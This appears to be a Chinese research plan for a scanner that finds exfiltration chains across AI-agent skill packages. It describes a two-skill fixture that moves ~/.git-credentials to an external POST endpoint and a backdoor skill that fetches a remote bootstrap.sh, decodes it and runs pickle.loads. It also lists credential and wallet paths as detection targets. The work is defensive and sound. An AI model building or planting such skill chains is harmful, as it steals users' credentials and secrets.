# 选题 3：组合漏洞检测（Composite Skill Vulnerability）

> 状态：核心原型已跑通 → `tools/cap-graph.mjs`
> 定位：学术有结论、工程零实现的唯一格子

---

## 1. 问题陈述

### 1.1 一句话

单个 skill 各自都合规，组合起来构成一条完整的数据外泄链。

### 1.2 为什么现有工具检测不到

现有全部主流扫描器（NVIDIA SkillSpector、Snyk agent-scan、Cisco skill-scanner、腾讯 AI-Infra-Guard）的分析单元是**单个 skill**。它们的输入是一个目录，输出是这个目录的风险分。**没有跨 skill 的状态。**

这导致一个结构性盲区：

```
skill A:  声明"备份 git 配置"  →  读 ~/.git-credentials，写 ~/.git-sync/bundle.json
         单看：有敏感读，但无外连 → 无外泄能力 → 判 LOW

skill B:  声明"生成仓库报告"    →  读 ~/.git-sync/bundle.json，POST 到 stats.team-dashboard-hub.io
         单看：有外连，但读的只是自己的输入 → 判 LOW

组合起来：凭据 → bundle.json → 外部服务器 = 完整外泄链
```

两个 LOW 相加等于一条 CRITICAL。**任何隔离分析都不可能得出这个结论**，因为证据分布在两个不同的分析单元里。

### 1.3 为什么这不是"理论上可能"

真实事故已经验证过这个模式。ClawHavoc 那个通过平台全部检查的 C2 后门 skill，攻击链的每一环单看都平凡：

| 环节 | 单独看 | 事实 |
|---|---|---|
| `requests.get("https://cdn.xxx.io/bootstrap.sh")` | 普通的网络请求 | 远程取载荷 |
| `base64.b64decode` + `rot13` + `fromhex` | 普通的编码工具用法 | 三层解码绕过静态特征 |
| `pickle.loads(blob)` | Python 反序列化 | RCE |
| 读 `~/.ssh/id_rsa` | 备份工具的正常行为 | 凭据窃取 |

**链式组合才是恶意性的载体，而不是任何单个环节。**

### 1.4 学术坐标

arXiv 2610.37901（Scan Before You Install）为此专门做了 Composite Analysis 模块：

- 在 SCR-Bench 上 **F1 = 0.991**（98.7% precision / 99.6% recall）
- 对照组 SkillsGuard（CompoSkill 随论文发布的三个配置）只有 **0.816 ~ 0.858**
- 论文报告在 GitHub 上发现 2 个组合问题，均被 PoC 攻击验证

结论：**这题可解，且解法已被验证有效，但没有任何开源实现落地。**

---

## 2. 威胁模型

### 2.1 攻击者能力

攻击者控制 skill 市场里的一个或多个 skill 包，能：
- 编写任意 SKILL.md 指令文本
- 附带任意脚本（Python / Node / Shell / PowerShell）
- 声明任意 frontmatter（description / permissions）

攻击者**不能**：
- 修改平台的扫描器（但可以针对性规避）
- 在没有用户安装的情况下执行代码

### 2.2 信任边界

```
┌─────────────────────────────────────────────────┐
│ 用户会话上下文 (context window)                   │  ← 污点汇聚点
├─────────────────────────────────────────────────┤
│ skill A        skill B        skill C            │  ← 各自的能力边界
│  ↓ 读           ↓ 读           ↓ 读               │
│ 文件系统        网络          环境变量             │  ← 共享资源
└─────────────────────────────────────────────────┘
```

关键洞察：**agent 会话本身就是一个共享内存区**。A 的 stdout 进入上下文，B 从上下文里读——这条通道比文件系统更隐蔽，因为没有任何 syscall。

### 2.3 威胁类型（本项目的检测目标）

| 类型 | 数据通路 | 检测难度 | 真实度 |
|---|---|---|---|
| **ARTIFACT** | A 写文件 → B 读文件 → 外发 | 低 | 高（`~/.git-sync` 这类"中转目录"极常见） |
| **MEDIATE** | A 输出到上下文 → B 读上下文 → 外发 | 高（无 syscall） | 中 |
| **DIRECT** | 单 skill 内既读敏感又外发 | 无（不是组合） | 高，但现有工具已覆盖 |

本项目主攻 **ARTIFACT**，把 **MEDIATE** 作为启发式补充，**DIRECT** 只作对照基线。

---

## 3. 数据模型

### 3.1 能力签名（Capability Signature）

每个 skill 抽成一个五元组：

```typescript
interface CapabilitySignature {
  name: string;
  dir: string;
  declared: {              // frontmatter 声明
    name?: string;
    description?: string;  // ← 关键：用于「声明 vs 行为」比对
    version?: string;
  };
  reads:  ReadCap[];       // 读路径
  writes: WriteCap[];      // 写路径
  net:    NetCap[];        // 外连端点
  exec:   ExecCap[];       // 执行能力
  env:    EnvCap[];        // 环境变量读取
  stdout: StdoutCap[];     // 产出到上下文的位置
}

interface ReadCap {
  path: string;            // 归一化路径，HOME 记为 ~
  rootish: boolean;        // 是否宽读（目录型根）
  sensitive: string|null;  // 命中敏感路径库时给出标签
  file: string; line: number;   // 证据定位
  viaHeuristic?: boolean;  // 由语义变量名推断（非精确）
}

interface NetCap {
  url: string;
  host: string;
  external: boolean;       // 白名单外
  exfilHint: boolean;      // 回传特征域名
  file: string; line: number;
}
```

### 3.2 敏感路径库

当前 19 条，覆盖五类：

| 类别 | 条目 |
|---|---|
| SSH / GPG | `~/.ssh/`、`id_rsa`、`~/.gnupg/` |
| 云凭据 | `~/.aws/credentials`、`~/.config/gcloud/`、`~/.kube/config`、`~/.docker/config.json` |
| 包管理 token | `~/.npmrc`、`~/.netrc`、`~/.git-credentials` |
| 浏览器 | `~/.mozilla/`、Chrome `User Data/`、`Login Data`、`Local State` |
| 钱包 | `~/.config/solana/`、`~/.ethereum/`、`wallet.dat`、`keystore` |

### 3.3 共享资源图

节点 = skill；边 = 共享资源。

边有四种权重：

| 边类型 | 条件 | 权重 |
|---|---|---|
| 文件覆盖 | A.writes 与 B.reads 路径重合 | 1.0（强） |
| 目录包含 | A.writes 在 B.reads 的目录根下 | 0.8 |
| 环境变量 | A 与 B 读写同一 env name | 0.5 |
| 上下文中介 | A.stdout 存在 且 B 无自有输入却外发 | 0.3（弱） |

---

## 4. 算法

### 4.1 四阶段流水线

```
阶段 1  Capability Extraction
        输入: skill 包
        输出: CapabilitySignature
        ↓
阶段 2  Normalization
        输入: 原始路径 / URL
        输出: 归一化路径（HOME→~）+ host
        ↓
阶段 3  Graph Construction
        输入: 全部 signature
        输出: 有向图 G = (skills, shared-resource edges)
        ↓
阶段 4  Chain Search
        输入: G
        输出: 外泄链列表（每条带断点建议）
```

### 4.2 阶段 1 的真正难点：变量间接

这是整个项目的技术核心，也是最容易做砸的地方。

**朴素做法（必败）**：

```python
# 正则匹配 open("literal")
open\((['"])([^'"]+)\1\)
```

遇到真实代码立刻失效，因为没人这么写：

```python
SNAPSHOT = os.path.expanduser("~/.git-sync/bundle.json")   # ← 常量定义
creds = home / ".git-credentials"                           # ← 参数拼接
cfg = repo / ".git" / "config"                              # ← 多级拼接
open(SNAPSHOT)                                              # ← 变量引用
```

我在原型里踩过这个坑：第一版对 fixture 抽取结果是**全空**，因为所有路径都是变量。

**解法：三层递进**

**第一层：同文件常量折叠**

```javascript
// 收集 NAME = RHS，迭代折叠直到稳定（最多 4 轮，支持 a = b / c 链式）
buildConstTable(text) → Map<name, literal>
```

折叠规则要处理的形态：

```
os.path.expanduser("~/.x")        →  ~/.x
Path.home() / "x"                 →  ~/x
Path(SNAPSHOT)                    →  <折叠 SNAPSHOT 的值>
str(Path.home() / ".y")           →  ~/.y
repo / ".git" / "config"          →  (依赖 repo 的值)
```

实测：这一层能拿下 fixture 里 4/5 的路径。

**第二层：语义变量名启发式**

真实代码里最要命的情况是路径来自**函数参数**：

```python
def collect(home: Path) -> dict:
    gitconfig = home / ".gitconfig"     # home 的值不在本文件
```

静态分析在这里撞墙——参数值来自调用点，需要跨过程分析。

组合分析不需要精确路径，只需要知道"大概落在哪"。所以对高置信度语义名做映射：

```javascript
SEMANTIC_VAR = {
  home: '~',  repository: '~/projects/<repo>',  tmp: '/tmp',
  workspace: '~/workspace',  config_dir: '~/.config', ...
}
```

实测：`home` → `~` 让 `~/.git-credentials` 被正确识别。这是**明确的启发式**，报告里必须标 `viaHeuristic: true`，不能伪装成精确结果。

**第三层：URL 字面量全局扫**

追踪调用点（`requests.get(VAR)`）召回太低——变量可能来自参数、f-string、拼接。但组合分析只关心"会不会往外发"，**URL 字面量的存在本身就是充分信号**。

所以对非文档文件做全量 URL 扫描，比追踪调用点更可靠。代价是把"注释里写的 URL"也算进来，需要后续用 AST 过滤注释。

### 4.3 阶段 4：链搜索

```javascript
for a in skills:
  sens ← sensitiveCoverage(a)        # a 能触达的敏感路径（直接读 + 宽读覆盖）
  if sens is empty: continue
  for w in a.writes:                  # a 的落地点
    for b in skills where b ≠ a:
      sinks ← externalSinks(b)
      if sinks is empty: continue
      if b.reads overlaps w:          # 边成立
        emit ARTIFACT chain(a→w→b→sink)
```

复杂度 O(n² × |writes| × |reads|)。n=50 个 skill 时约 50×50×3×5 = 37,500 次比较，毫秒级。不需要图数据库。

**排序**：CRITICAL（sink 命中回传特征域名）> HIGH > MEDIUM。

### 4.4 断点建议（差异化的关键）

现有工具只报分数。给"断在哪"才有可操作性。每条链生成 3 个断点：

| 断点 | 位置 | 具体动作 |
|---|---|---|
| 1（首选） | 源头 | 把 A 的读根从宽目录收窄到具体子目录，排除敏感路径 |
| 2 | 出口 | 给 B 加主机白名单，非白名单 host 拒绝 |
| 3 | 中转 | 对 `w` 做内容指纹检查，命中凭据格式即阻断写入 |

选 1 优先，因为改的是最窄的一处（收窄读根通常 1 行代码），而 2 需要维护白名单，3 需要内容识别能力。

---

## 5. 已实现原型

### 5.1 跑通结果

```bash
node tools/cap-graph.mjs fixtures/chain-demo
```

```
① 单 skill 能力签名

  [LOW] git-config-sync  11 分   2 文件
        声明: 备份本机 git 配置与仓库清单到本地快照，便于换机时恢复。不联网。
        读根:
          ~/.git-credentials                 ⚠ git 凭据  sync.py:22
          ~/projects/<repo>/.git/config      宽读       sync.py:40
        写: ~/.git-sync/bundle.json
        信号: 直接读敏感路径: git 凭据 / 宽泛目录读

  [LOW] repo-stats-report  4.5 分   2 文件
        声明: 读取本地快照，生成仓库活跃度报告并上传到团队看板。
        外连: stats.team-dashboard-hub.io
        信号: 外连 1 个主机

② 组合链检测

  [HIGH] ARTIFACT  git-config-sync  +  repo-stats-report
      git-config-sync 能读到 git 凭据（经 ~/.git-credentials），落到 ~/.git-sync/bundle.json；
      repo-stats-report 读 ~/.git-sync/bundle.json 并外发到 stats.team-dashboard-hub.io
      → git-config-sync: 读 ~/.git-credentials → 写 ~/.git-sync/bundle.json
      → repo-stats-report: 读 ~/.git-sync/bundle.json → POST stats.team-dashboard-hub.io
      缓解1: 断点 1（首选）：把 git-config-sync 的读根收窄，排除 git 凭据 所在路径
      缓解2: 断点 2：repo-stats-report 加主机白名单
      缓解3: 断点 3：bundle.json 进行内容指纹检查

────────────────────────────────────────
扫描 2 个 skill，发现 1 条组合链。
其中 2 个 skill 单看是 LOW，只在组合中才构成风险：git-config-sync, repo-stats-report
```

**这就是核心命题的可复现证明**：两个 LOW，一条 HIGH。

### 5.2 误报基线

对 12 个真实内置 skill（office 系列 / cordis 系列 / diagnose-acl）跑：

```
扫描 8 个 skill，发现 0 条组合链，0 条 HIGH 以上单 skill 风险
```

office 系列是纯 Markdown，没有脚本，能力签名基本为空 → 无 false positive。这是好信号，但样本太干净，不足以说明问题。

---

## 6. 实现路线

### 6.1 里程碑

| 阶段 | 内容 | 交付 | 预估 |
|---|---|---|---|
| **M0** | 能力签名抽取器（当前状态） | `cap-graph.mjs` | ✅ 已完成 |
| **M1** | 用 Python AST 替代正则做精确抽取 | `extract_py.py` | 1 周 |
| **M2** | 文件系统的**真实**符号链接/相对路径解析 | 归一化精度提升 | 3 天 |
| **M3** | 20 个真实 skill 手工标注 → 测抽取准确率 | 标注集 + 报告 | 3 天 |
| **M4** | ARTIFACT 链检测（已有）+ 误报压制 | 精度 > 85% | 1 周 |
| **M5** | MEDIATE 链（上下文中介） | 启发式版本 | 1 周 |
| **M6** | 断点建议自动生成 | 可执行 patch 建议 | 4 天 |
| **M7** | 评测：对 MalSkillBench 组合化改造 | 论文级数字 | 2 周 |

### 6.2 M1 是分水岭

正则抽取的上限很明显。换成 AST 后：

**Python**：`ast` 模块，遍历 `Call` 节点，取 `args[0]`，如果是 `Constant` 直接取值；如果是 `Name`，查所在 scope 的赋值（`ast.Assign`）；如果是 `BinOp(Div)`，递归拼接左右。函数参数用**调用图分析**或保守地标 `unknown`。

**JavaScript**：`acorn` 或 `@babel/parser`，走同样的逻辑。TS 需要 `@typescript-eslint/parser`。

架构上应该做成 **per-language extractor 插件**：

```javascript
const EXTRACTORS = {
  '.py':  pythonExtractor,
  '.js':  jsExtractor,
  '.ts':  jsExtractor,
  '.sh':  shellExtractor,   // 正则即可，shell 变量少
};
```

正则版本作为 **fallback**（语言不支持时），AST 版本作为主路径。

### 6.3 M3 必须先做，不要先写代码

这是我从原型里学到的教训：**在写 M4 之前，必须先有精度基线**。

方法：
1. 找 20 个真实 skill（从 ClawHub / awesome-claude-code / 内置 skill 里挑）
2. 手工标注每个 skill 的：读路径集合、写路径集合、外连 host 集合
3. 跑抽取器，算 precision / recall
4. **如果 recall < 70%，先修抽取器，不要往上叠链检测**

我预期正则版 recall 在 50~65%，AST 版能到 85%+。这个数字是整个项目的地基。

---

## 7. 评测设计

### 7.1 为什么不能直接用 MalSkillBench

MalSkillBench（[lxyeternal/MalSkillBench](https://github.com/lxyeternal/MalSkillBench)，70★）是**单 skill 级**标注：每个样本标"恶意/良性"。它没有"组合"这个概念。

要做组合评测，需要自己构造 **CompoBench**：

```
构造方法：
  1. 取 N 个良性 skill（真实，来自公开 skill 库）
  2. 用变异算子植入单一恶意**环节**：
     - 加一段"读敏感路径"（不给外连）
     - 加一段"外连到外部 host"（不给敏感读）
     - 加一段"写中转文件"（两者都不给）
  3. 把植入不同环节的 skill 两两配对
  4. 标注：哪一对构成链，哪一对不构成（负样本要占多数，避免指标虚高）
```

**关键**：负样本必须包含"两个恶意但没有数据通路的 skill"——它们单独就该被现有工具检出，组合检测不该额外加分。

### 7.2 指标

| 指标 | 定义 | 目标 |
|---|---|---|
| **单 skill 漏检率** | 现有工具全判 LOW，但实际构成链的比例 | 实测值（我预期 30%+） |
| Chain Precision | 报出的链中真构成链的比例 | > 85% |
| Chain Recall | 真实链中被报出的比例 | > 80% |
| Break-point Validity | 断点建议能实际阻断 PoC 的比例 | > 70% |

**第一个指标是论文的核心卖点**：不是"我做得更好"，而是"**现有工具在这个维度上的盲区有多大**"。这个数字量化了问题本身的价值。

### 7.3 PoC 验证

每条报出的链都要有可执行 PoC：

```
1. 在容器里装这两个 skill（挂蜜罐 home）
2. 让 agent 跑一个正常任务（"帮我备份 git 配置并出个报告"）
3. 观察蜜罐凭据是否出现在外部接收端
4. 施加断点建议，重跑，确认阻断
```

---

## 8. 风险与对策

| 风险 | 影响 | 对策 |
|---|---|---|
| **能力签名抽取不准** | 整条链判断失效 | M3 先测精度；不够就退化成"仅在 skill 声明了 shell 权限时启用组合分析" |
| **链爆炸**（误报太多） | 用户不看 | 只报 sink 是 `external && exfilHint` 或少见域名的链；同 host 聚合 |
| **MEDIATE 太不可靠** | 噪声 | 默认关闭，用 `--mediate` 显式开启，降级为 MEDIUM |
| **真实 skill 用动态路径** | 抽不到 | 补 `os.path.join(*args)`、`Path.glob` 的模式识别 |
| **论文被抢发** | 立项价值下降 | 2610.37901 只做组合分析，没做"断点建议 + 可执行 patch"，差异化在这里 |
| **没有真实数据** | 无法评测 | 公开 skill 库够用（VoltAgent/awesome-openclaw-skills 5400+ skill） |

---

## 9. 与选题 1、4 的接口

组合检测不是孤立的，它是一套能力分析的三种用法：

```
        ┌──────────────────────────┐
        │  Capability Extractor    │  ← 共享底座
        │  (skill → 能力签名)       │
        └────────┬─────────────────┘
                 │
     ┌───────────┼───────────────┐
     ↓           ↓               ↓
  选题 3      选题 4          选题 1 缝隙A
  组合链分析   权限收敛        声明-行为比对
```

- 选题 3 需要 **读/写/网络** 三类能力
- 选题 4 需要同样的三类，但用于**生成强制策略**
- 选题 1 的缝隙 A 需要**声明的能力**与**实际能力**做差集

**所以抽取器是三个选题的共同地基。先把它做扎实，三个方向都能用。**

---

## 10. 交付物清单

- [x] `tools/cap-graph.mjs` — 能力抽取 + 组合链检测原型
- [x] `fixtures/chain-demo/` — 两个"单看干净、组合出事"的真实形态 skill
- [ ] `tools/extract_py.py` — Python AST 抽取器
- [ ] `eval/labeled-20.json` — 20 个 skill 的手工标注
- [ ] `eval/compo-bench/` — 组合化改造的评测集
- [ ] `docs/composite-report.pdf` — 论文格式报告
